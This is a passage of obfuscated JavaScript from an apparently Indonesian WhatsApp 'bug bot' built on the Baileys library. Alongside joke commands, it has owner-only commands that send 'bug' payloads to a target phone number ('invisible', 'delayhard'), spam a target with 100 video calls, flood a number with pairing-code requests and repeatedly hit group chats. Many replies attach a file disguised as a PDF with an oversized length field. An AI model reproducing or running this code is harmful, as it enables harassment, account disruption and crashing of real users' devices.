                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            let _0x5287d0 = _0x1148d3 + "@s.whatsapp.net";
            let _0x138820 = "𝐒𝐮𝐤𝐬𝐞𝐬 𝐒𝐞𝐧𝐝 𝐁𝐮𝐠 𝐓𝐨 𝐓𝐚𝐫𝐠𝐞𝐭 " + _0x1148d3 + "\n";
            if (_0x5287d0 === _0x341ad3) {
              reply("bro mencoba ngebug developer🐭");
            } else {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '☀',
                  'key': _0x160d38.key
                }
              });
              await _0x117921(0x9c4);
              try {
                {
                  _0x1be872(_0x5287d0);
                  _0x35532b(_0x5287d0);
                }
                await _0x3333a9(_0x1148d3, _0x585090, "Delay Hard");
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'react': {
                    'text': '✅',
                    'key': _0x160d38.key
                  }
                });
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'image': _0x65189a,
                  'caption': _0x138820,
                  'footer': "© D-NIKA V14 GEN 1",
                  'buttons': [{
                    'buttonId': ".owner",
                    'buttonText': {
                      'displayText': "Developer"
                    }
                  }],
                  'viewOnce': true,
                  'headerType': 0x6
                }, {
                  'quoted': _0x1b4be7
                });
              } catch (_0x3af867) {
                console.erorr(_0x3af867);
              }
            }
          }
        }
        break;
      case "invis4":
      case "invis3":
      case "invis3":
      case "invisible":
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!q) {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Penggunaan " + (_0x22efe9 + _0x585090) + " 628xxx",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            let _0x22e8ba = q.replace(/[^0-9]/g, '');
            if (_0x22e8ba.startsWith('0')) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            let _0x2b5a6c = _0x22e8ba + "@s.whatsapp.net";
            let _0x2ef0fa = "𝐒𝐮𝐤𝐬𝐞𝐬 𝐒𝐞𝐧𝐝 𝐁𝐮𝐠 𝐓𝐨 𝐓𝐚𝐫𝐠𝐞𝐭 " + _0x22e8ba + "\n";
            if (_0x2b5a6c === _0x341ad3) {
              reply("bro mencoba ngebug developer🐭");
            } else {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '☀',
                  'key': _0x160d38.key
                }
              });
              await _0x117921(0x9c4);
              try {
                {
                  _0x514924(_0x2b5a6c);
                  _0x514924(_0x2b5a6c);
                }
                await _0x3333a9(_0x22e8ba, _0x585090, "Delay Hard");
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'react': {
                    'text': '✅',
                    'key': _0x160d38.key
                  }
                });
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'image': _0x65189a,
                  'caption': _0x2ef0fa,
                  'footer': "© D-NIKA V14 GEN 1",
                  'buttons': [{
                    'buttonId': '.owner',
                    'buttonText': {
                      'displayText': 'Developer'
                    }
                  }],
                  'viewOnce': true,
                  'headerType': 0x6
                }, {
                  'quoted': _0x1b4be7
                });
              } catch (_0x39e471) {
                console.erorr(_0x39e471);
              }
            }
          }
        }
        break;
      case "invis6":
      case 'invis5':
      case 'delaycombo':
      case "delayhard":
        {
          if (!_0x473a8c && !_0x19b9ff && !_0x331546) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Khusus Owner",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!q) {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Penggunaan " + (_0x22efe9 + _0x585090) + " 628xxx",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            let _0x207862 = q.replace(/[^0-9]/g, '');
            if (_0x207862.startsWith('0')) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            let _0x428612 = _0x207862 + "@s.whatsapp.net";
            let _0x1f8348 = "𝐒𝐮𝐤𝐬𝐞𝐬 𝐒𝐞𝐧𝐝 𝐁𝐮𝐠 𝐓𝐨 𝐓𝐚𝐫𝐠𝐞𝐭 " + _0x207862 + "\n";
            if (_0x428612 === _0x341ad3) {
              reply("bro mencoba ngebug developer🐭");
            } else {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '☀',
                  'key': _0x160d38.key
                }
              });
              await _0x117921(0x9c4);
              try {
                {
                  _0x488d84(_0x428612);
                  _0x514924(_0x428612);
                }
                await _0x3333a9(_0x207862, _0x585090, "Delay Hard");
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'react': {
                    'text': '✅',
                    'key': _0x160d38.key
                  }
                });
                _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'image': _0x65189a,
                  'caption': _0x1f8348,
                  'footer': "© D-NIKA V14 GEN 1",
                  'buttons': [{
                    'buttonId': ".owner",
                    'buttonText': {
                      'displayText': "Developer"
                    }
                  }],
                  'viewOnce': true,
                  'headerType': 0x6
                }, {
                  'quoted': _0x1b4be7
                });
              } catch (_0x3b574f) {
                console.erorr(_0x3b574f);
              }
            }
          }
        }
        break;
      case 'out':
        {
          if (!_0x160d38.isGroup) {
            return _0x169aea("Khusus Bug Grup!!!");
          }
          if (!_0x19b9ff) {
            return _0x169aea("*Can only be used in bot numbers*");
          }
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "*Succes*",
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
          {
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
            await _0x39e6d4(_0x160d38.chat);
          }
        }
        break;
        async function _0x5c05c5(_0x426ba) {
          try {
            await _0x5e8bb6.offerCall(_0x426ba, {
              'video': true
            });
            console.log(chalk.white.bold("Success Send Offer Video Call To Target"));
          } catch (_0x4843d5) {
            console.error(chalk.white.bold("Failed Send Offer Video Call To Target:", _0x4843d5));
          }
        }
      case "stelp":
      case "spamtelp":
        {
          if (!_0x19b9ff && !_0x473a8c && !_0x331546) {
            return _0x310064("Fitur ini Khusus Owner");
          }
          if (!q) {
            _0x310064("Penggunaan " + (_0x22efe9 + _0x585090) + " 628xxx");
          } else {
            let _0x5262e8 = q.replace(/[^0-9]/g, '');
            if (_0x5262e8.startsWith('0')) {
              return _0x310064("• Nomor dimulai dengan angka 0. Gantilah dengan nomor yang berawalan kode negara\n\nExample : " + (_0x22efe9 + _0x585090) + " 628xxx");
            }
            let _0x4b4d71 = _0x5262e8 + "@s.whatsapp.net";
            if (_0x4b4d71 === "6283891457614@s.whatsapp.net") {
              _0x169aea("*Developernya seleb kocak, gabakal diangkat telp gw👺*");
            } else {
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '📲',
                  'key': _0x160d38.key
                }
              });
              await _0x117921(0x5dc);
              await _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'react': {
                  'text': '🎉',
                  'key': _0x160d38.key
                }
              });
              _0x310064("*Succes spam call to target " + _0x5262e8 + '*');
              _0x5e8bb6.sendMessage(_0x4b4d71, {
                'text': "halo mass"
              });
              for (let _0x3c09c1 = 0x0; _0x3c09c1 < 0x64; _0x3c09c1++) {
                _0x5c05c5(_0x4b4d71);
                await _0x117921(0x7d0);
              }
              _0x5e8bb6.sendMessage(_0x4b4d71, {
                'text': "halo mass"
              });
            }
          }
        }
        break;
      case "spampair":
        {
          if (!_0x19b9ff) {
            return _0x310064("Fitur ini Khusus Owner");
          }
          if (!_0x316a70) {
            return _0x310064("*Example:* " + (_0x22efe9 + _0x585090) + " +628xxxxxx|150");
          }
          _0x310064("proses...");
          let [_0x2433bf, _0x2de7e7 = "200"] = _0x316a70.split('|');
          let _0x5c777c = _0x2433bf.replace(/[^0-9]/g, '').trim();
          let {
            default: _0x4ffca7,
            useMultiFileAuthState: _0x110881,
            fetchLatestBaileysVersion: _0x463ec6
          } = require('@whiskeysockets/baileys');
          let {
            state: _0x50076b
          } = await _0x110881("pepek");
          let {
            version: _0xb3500e
          } = await _0x463ec6();
          let _0x3f94a9 = require("pino");
          let _0x138c08 = await _0x4ffca7({
            'auth': _0x50076b,
            'version': _0xb3500e,
            'logger': _0x3f94a9({
              'level': "fatal"
            })
          });
          for (let _0x35eb92 = 0x0; _0x35eb92 < _0x2de7e7; _0x35eb92++) {
            await _0x117921(0x5dc);
            let _0x4bb783 = await _0x138c08.requestPairingCode(_0x5c777c);
            await console.log("_Succes Spam Pairing Code - Number : " + _0x5c777c + " - Code : " + _0x4bb783 + '_');
          }
          await _0x117921(0x3a98);
        }
        break;
      case "cekganteng":
        {
          if (!_0x253028[0x0]) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "NAMA LU MANA??",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          const _0x1eaa65 = ["cuman 10% doang", "20% kurang ganteng soal nya", "0% karna nggak ganteng", "30% mayan gantengg", "40% ganteng", "50%Otw cari janda😎", "60% Orang Ganteng", "70%Ganteng bet", "80% gantengggg parah", "90% Ganteng idaman ciwi ciwi", "100% Ganteng Bgt bjirr"];
          const _0xf2e608 = _0x1eaa65[Math.floor(Math.random() * _0x1eaa65.length)];
          const _0x3bb1dd = "𝗧𝗲𝗿𝗻𝘆𝗮𝘁𝗮 *" + _0x253028[0x0] + "* *" + _0xf2e608 + "*\n";
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x3bb1dd,
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "cekkhodam":
      case "cekkodam":
        {
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "nama siapa yang mau di cek khodam nya",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          const _0x30bca1 = ["pecel lele", "kumis lele", "Ambatron", "Ambatukam", "Kacang Hijau", "Kulkas mini", "Burung beo", "Air", "Api", 'Batu', "Magnet", "Sempak", "Botol Tupperware", "Badut Mixue", "Sabun GIV", "Sandal Swallow", 'Jarjit', 'Ijat', "Fizi", "Mail", "Ehsan", "Upin", "Ipin", "sungut lele", "Tok Dalang", 'Opah', "Opet", 'Alul', "Pak Vinsen", "Maman Resing", "Pak RT", "Admin ETI", "Bung Towel", "Lumpia Basah", "Bjorka", "Hacker", "Martabak Manis", "Baso Tahu", "Tahu Gejrot", "Dimsum", 'Seblak', "Aromanis", "Gelembung sabun", "Kuda", "Seblak Ceker", "Telor Gulung", "Tahu Aci", "Tempe Mendoan", "Nasi Kucing", "Kue Cubit", "Tahu Sumedang", "Nasi Uduk", "Wedang Ronde", "Kerupuk Udang", "Cilok", 'Cilung', "Kue Sus", 'Jasuke', "Seblak Makaroni", "Sate Padang", "Sayur Asem", "Kromboloni", "Marmut Pink", "Belalang Mullet", "Kucing Oren", "Lintah Terbang", "Singa Paddle Pop", "Macan Cisewu", "Vario Mber", "Beat Mber", "Supra Geter", "Oli Samping", "Knalpot Racing", "Jus Stroberi", "Jus Alpukat", "Alpukat Kocok", "Es Kopyor", "Es Jeruk", "@whiskeysockets/baileys", 'chalk', "gradient-string", "@adiwajshing", "d-scrape", "undefined", "cannot read properties", 'performance-now', 'os', 'node-fetch', "form-data", "axios", "util", "fs-extra", "scrape-primbon", 'child_process', "emoji-regex", "check-disk-space", 'perf_hooks', "moment-timezone", "cheerio", 'fs', 'process', "require( . . . )", "import ... from ...", 'rate-overlimit', "Cappucino Cincau", "Jasjus Melon", "Teajus Apel", "Pop ice Mangga", "Teajus Gulabatu", "Air Selokan", "Air Kobokan", "TV Tabung", "Keran Air", "Tutup Panci", "Kotak Amal", "Tutup Termos", "Tutup Botol", "Kresek Item", "Kepala Casan", "Ban Serep", "Kursi Lipat", "Kursi Goyang", "Kulit Pisang", "Warung Madura", "Gorong-gorong"];
          let _0x4049fb = _0x30bca1[Math.floor(_0x30bca1.length * Math.random())];
          const _0x34487a = "*Ternyata Khodam " + _0x316a70 + " adalah:* " + _0x4049fb;
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': _0x34487a,
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "addmurbuggc":
        if (!_0x19b9ff) {
          return;
        }
        if (!_0x160d38.isGroup) {
          return _0x310064("Lakukan Didalem Grup!");
        }
        if (!_0x19b9ff) {
          return _0x310064("Fitur owner");
        }
        _0xab5cb6.push(_0x160d38.chat);
        fs.writeFileSync('./database/unli.json', JSON.stringify(_0xab5cb6));
        _0x310064("Seluruh Member Grup, Sudah Dapat Mengakses Bot Nika!");
        break;
      case "delmurbuggc":
        {
          if (!_0x160d38.isGroup) {
            return _0x310064("Lakukan Didalam Grup!");
          }
          if (!_0x19b9ff) {
            return _0x310064("Fitur owner");
          }
          _0xab5cb6.splice(_0x160d38.chat);
          fs.writeFileSync('./database/unli.json', JSON.stringify(_0xab5cb6));
          _0x169aea("Seluruh Member Grup Kini Tidak Dapat Mengakses Bot, Silahkan Chat Owner Bot Untuk Membeli Akses!");
        }
        break;
      case "reactch":
      case "spamreact":
        {
          if (!_0x19b9ff) {
            return _0x169aea("Khusus Owner");
          }
          if (!q) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': ".reactch linkpesan 😂",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x253028[0x0] || !_0x253028[0x1]) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Wrong Format",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x253028[0x0].includes("https://whatsapp.com/channel/")) {
            return _0x160d38.reply("Link tautan tidak valid");
          }
          let _0x5d3c69 = _0x253028[0x0].split('/')[0x4];
          let _0x3c161c = _0x253028[0x0].split('/')[0x5];
          let _0x1860bb = await _0x5e8bb6.newsletterMetadata("invite", _0x5d3c69);
          await _0x5e8bb6.newsletterReactMessage(_0x1860bb.id, _0x3c161c, _0x253028[0x1]);
          _0x169aea("Berhasil mengirim reaction " + _0x253028[0x1] + " ke dalam channel " + _0x1860bb.name);
        }
        break;
      case 'sertifikattolol':
        {
          if (_0x253028.length === 0x0) {
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "❗ Silakan masukkan teks untuk sertifikat.\n\nContoh: *.tolol Jamal*"
            }, {
              'quoted': _0x160d38
            });
            break;
          }
          const _0x181d4d = _0x253028.join(" ");
          const _0xc3c3b = 'https://api.siputzx.my.id/api/m/sertifikat-tolol?text=' + encodeURIComponent(_0x181d4d);
          try {
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'image': {
                'url': _0xc3c3b
              },
              'caption': "🖼️ *Sertifikat Tolol Untuk " + _0x181d4d + '*'
            }, {
              'quoted': _0x160d38
            });
          } catch (_0x40c9e2) {
            console.error("Error mengambil gambar:", _0x40c9e2.message);
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "❌ Gagal mengambil gambar. Pastikan API aktif atau coba lagi nanti!"
            }, {
              'quoted': _0x160d38
            });
          }
          break;
        }
      case "clsesi":
      case "clearsession":
        {
          const _0x39c803 = fs.readdirSync("./session").filter(_0x45308d => _0x45308d !== "creds.json");
          const _0x64c090 = fs.readdirSync('./library/database/sampah').filter(_0x3bd521 => _0x3bd521 !== 'A');
          for (const _0x4e0fe2 of _0x39c803) {
            await fs.unlinkSync("./session/" + _0x4e0fe2);
          }
          for (const _0x5524d1 of _0x64c090) {
            await fs.unlinkSync("./library/database/sampah/" + _0x5524d1);
          }
          _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'text': "*Berhasil membersihkan sampah ✅*\n*" + _0x39c803.length + "* sampah session\n*" + _0x64c090.length + "* sampah file",
            'contextInfo': {
              'document': fs.readFileSync('./package.json'),
              'filename': "depayy",
              'mimetype': "application/pdf",
              'fileLength': 0x4b3b4ca85a86c4000000000000000000,
              'pageCount': 0xa675d7,
              'mentionedJid': [_0x160d38.sender],
              'externalAdReply': {
                'showAdAttribution': true,
                'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                'body': '☀',
                'previewType': "PHOTO",
                'thumbnail': _0x65189a,
                'sourceUrl': ''
              }
            }
          }, {
            'quoted': _0x1b4be7
          });
        }
        break;
      case "unblok":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': global.mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (_0x160d38.isGroup && !_0x160d38.quoted && !_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "@tag/nomornya" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          const _0x3e20a0 = !_0x160d38.isGroup ? _0x160d38.chat : _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x160d38.quoted ? _0x160d38.quoted.sender : _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + "@s.whatsapp.net" : '';
          await _0x5e8bb6.updateBlockStatus(_0x3e20a0, 'unblock');
          if (_0x160d38.isGroup) {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil membuka blokiran @" + _0x3e20a0.split('@')[0x0],
              'mentions': [_0x3e20a0]
            }, {
              'quoted': _0x160d38
            });
          }
        }
        break;
      case 'yts':
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "we dont talk" + "\n");
          }
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '🔎',
              'key': _0x160d38.key
            }
          });
          let _0x34c478 = await yts(_0x316a70);
          const _0x1f6daf = _0x34c478.all;
          let _0x3b79af = "\n    *[ Result From Youtube Search 🔍 ]*\n\n";
          for (let _0x3a570c of _0x1f6daf) {
            _0x3b79af += "* *Title :* " + _0x3a570c.title + "\n* *Durasi :* " + _0x3a570c.timestamp + "\n* *Upload :* " + _0x3a570c.ago + "\n* *Views :* " + _0x3a570c.views + "\n* *Author :* " + (_0x3a570c?.["author"]?.['name'] || "Unknown") + "\n* *Source :* " + _0x3a570c.url + "\n\n";
          }
          await _0x160d38.reply(_0x3b79af);
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '',
              'key': _0x160d38.key
            }
          });
        }
        break;
      case 'capcut':
        {
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "linknya" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70.startsWith("https://")) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Link tautan tidak valid",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          await _0x5e8bb6.sendMessage(_0x160d38.chat, {
            'react': {
              'text': '🕖',
              'key': _0x160d38.key
            }
          });
          await _0xbee971("https://api.skyzopedia.us.kg/api/download/capcut?url=" + _0x316a70).then(async _0x5c0066 => {
            if (!_0x5c0066.status) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Error! Result Not Found",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'video': {
                'url': _0x5c0066.result.video
              },
              'mimetype': "video/mp4",
              'caption': "*Sukses*"
            }, {
              'quoted': _0x160d38
            });
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'react': {
                'text': '',
                'key': _0x160d38.key
              }
            });
          })['catch'](_0x242d6b => _0x160d38.reply('Error'));
        }
        break;
      case "gitclone":
        {
          if (!_0x316a70) {
            return _0x160d38.reply("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "https://github.com/Depay/Nika" + "\n");
          }
          let _0x56eff4 = /(?:https|git)(?::\/\/|@)github\.com[\/:]([^\/:]+)\/(.+)/i;
          if (!_0x56eff4.test(_0x316a70)) {
            return _0x160d38.reply("Link tautan tidak valid");
          }
          try {
            let [, _0x39713f, _0x3023cb] = _0x253028[0x0].match(_0x56eff4) || [];
